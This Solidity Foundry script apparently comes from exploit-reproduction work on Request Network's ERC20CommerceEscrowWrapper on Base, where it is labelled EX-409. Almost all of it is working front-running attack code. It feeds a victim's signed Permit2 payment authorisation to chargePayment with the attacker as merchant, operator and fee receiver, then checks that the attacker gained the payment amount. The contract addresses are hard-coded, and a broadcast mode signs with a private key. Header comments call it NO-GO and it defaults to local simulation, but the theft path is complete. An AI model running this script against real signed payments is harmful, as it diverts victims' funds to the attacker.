// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

// EX-409 Request Network ERC20CommerceEscrowWrapper front-run helper.
//
// VERDICT: NO-GO. There is no live victim, no pending signed Permit2 authorization, no
// wrapper events/balance at the pinned block, and the gate (a victim-signed PaymentInfo
// authorization) cannot be manufactured permissionlessly. Do not broadcast.
//
// This script only helps reproduce the front-run IF an independent victim has signed a
// real ChargeParams payload and the payload owner explicitly authorises a local test.
// It reads every value from env; no keys, signatures, or secret material are stored here.
// Default mode (CONFIRM_BROADCAST != YES) simulates locally with no broadcast.
//
// Required env for simulation/broadcast of a real payload:
//   CHARGE_PARAMS_JSON is NOT parsed on-chain; parameters are passed individually:
//   PAYMENT_REFERENCE        uint64/bytes8 as decimal or 0x-hex (e.g. 0x1818181818181818)
//   PAYER                    address
//   TOKEN                    address (Base USDC 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913)
//   AMOUNT                   uint256 (base units)
//   MAX_AMOUNT               uint256 (base units)
//   PRE_APPROVAL_EXPIRY      uint256
//   AUTHORIZATION_EXPIRY     uint256
//   REFUND_EXPIRY            uint256
//   TOKEN_COLLECTOR          address (Permit2PaymentCollector)
//   COLLECTOR_DATA           hex bytes (victim Permit2 signature + optional ERC6492 wrapper)
//   ATTACKER_MERCHANT        optional; defaults to attacker address
//   ATTACKER_OPERATOR        optional; defaults to attacker address
//   FEE_BPS                  optional; defaults to 0
//   FEE_RECEIVER             optional; defaults to attacker address
//   CONFIRM_BROADCAST        must equal YES_I_UNDERSTAND_EX409 (run.sh enforces)
//   PRIVATE_KEY              only read in broadcast mode (never stored in files)

interface Vm {
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external returns (address);
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function startBroadcast(address signer) external;
    function stopBroadcast() external;
    function parseBytes(string calldata value) external pure returns (bytes memory);
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface IWrapper {
    struct ChargeParams {
        bytes8 paymentReference;
        address payer;
        address merchant;
        address operator;
        address token;
        uint256 amount;
        uint256 maxAmount;
        uint256 preApprovalExpiry;
        uint256 authorizationExpiry;
        uint256 refundExpiry;
        uint16 feeBps;
        address feeReceiver;
        address tokenCollector;
        bytes collectorData;
    }
    function chargePayment(ChargeParams calldata params) external;
    function commerceEscrow() external view returns (address);
    function erc20FeeProxy() external view returns (address);
    function getPaymentData(bytes8 paymentReference)
        external
        view
        returns (
            address payer,
            address merchant,
            uint96 amount,
            address operator,
            uint96 maxAmount,
            address token,
            uint48 preApprovalExpiry,
            uint48 authorizationExpiry,
            uint48 refundExpiry,
            bytes32 commercePaymentHash
        );
}

contract Frontrun {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant WRAPPER = 0x9A73b3774183d07d4a2b585B04982F2Ec672B03b;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant PERMIT2_COLLECTOR = 0x992476B9Ee81d52a5BdA0622C333938D0Af0aB26;

    event Plan(
        address attacker,
        address payer,
        address token,
        uint256 amount,
        bytes8 paymentReference,
        uint256 attackerTokenBalanceBefore,
        uint256 wrapperTokenBalanceBefore,
        bool broadcastMode
    );

    function _boolEq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }

    function _parseBytes8(string memory s) internal pure returns (bytes8 out) {
        bytes memory b = bytes(s);
        uint256 start = 0;
        if (b.length >= 2 && b[0] == "0" && (b[1] == "x" || b[1] == "X")) start = 2;
        require(b.length - start > 0 && b.length - start <= 16, "bad bytes8");
        uint64 v = 0;
        for (uint256 i = start; i < b.length; i++) {
            uint8 c = uint8(b[i]);
            uint64 nib;
            if (c >= 48 && c <= 57) nib = uint64(c - 48);
            else if (c >= 97 && c <= 102) nib = uint64(c - 87);
            else if (c >= 65 && c <= 70) nib = uint64(c - 55);
            else revert("bad hex");
            v = (v << 4) | nib;
        }
        out = bytes8(v);
    }

    function run() external {
        bool broadcastMode = _boolEq(vm.envOr("CONFIRM_BROADCAST", string("NO")), "YES_I_UNDERSTAND_EX409");

        string memory collectorHex = vm.envOr("COLLECTOR_DATA", string(""));
        require(bytes(collectorHex).length > 2, "NO_LIVE_PAYLOAD: set COLLECTOR_DATA to a real victim Permit2 signature; NO-GO package");

        address attacker;
        if (broadcastMode) {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            attacker = vm.addr(pk);
            vm.startBroadcast(pk);
        } else {
            attacker = vm.envOr("ATTACKER", address(0x000000000000000000000000000000000000dEaD));
            vm.deal(attacker, 1 ether);
            vm.startBroadcast(attacker);
        }

        IWrapper.ChargeParams memory p = IWrapper.ChargeParams({
            paymentReference: _parseBytes8(vm.envOr("PAYMENT_REFERENCE", string("0x1818181818181818"))),
            payer: vm.envOr("PAYER", address(0)),
            merchant: vm.envOr("ATTACKER_MERCHANT", attacker),
            operator: vm.envOr("ATTACKER_OPERATOR", attacker),
            token: vm.envOr("TOKEN", USDC),
            amount: vm.envUint("AMOUNT"),
            maxAmount: vm.envUint("MAX_AMOUNT"),
            preApprovalExpiry: vm.envUint("PRE_APPROVAL_EXPIRY"),
            authorizationExpiry: vm.envUint("AUTHORIZATION_EXPIRY"),
            refundExpiry: vm.envUint("REFUND_EXPIRY"),
            feeBps: uint16(vm.envOr("FEE_BPS", uint256(0))),
            feeReceiver: vm.envOr("FEE_RECEIVER", attacker),
            tokenCollector: vm.envOr("TOKEN_COLLECTOR", PERMIT2_COLLECTOR),
            collectorData: vm.parseBytes(collectorHex)
        });
        require(p.payer != address(0), "PAYER required");
        require(p.merchant == attacker && p.operator == attacker, "attacker must be merchant+operator");
        require(p.paymentReference != bytes8(0), "paymentReference required");

        uint256 attackerBefore = IERC20(p.token).balanceOf(attacker);
        uint256 wrapperBefore = IERC20(p.token).balanceOf(WRAPPER);
        emit Plan(attacker, p.payer, p.token, p.amount, p.paymentReference, attackerBefore, wrapperBefore, broadcastMode);

        IWrapper(WRAPPER).chargePayment(p);

        uint256 attackerAfter = IERC20(p.token).balanceOf(attacker);
        require(attackerAfter >= attackerBefore + p.amount, "unexpected attacker gain");

        vm.stopBroadcast();
    }
}
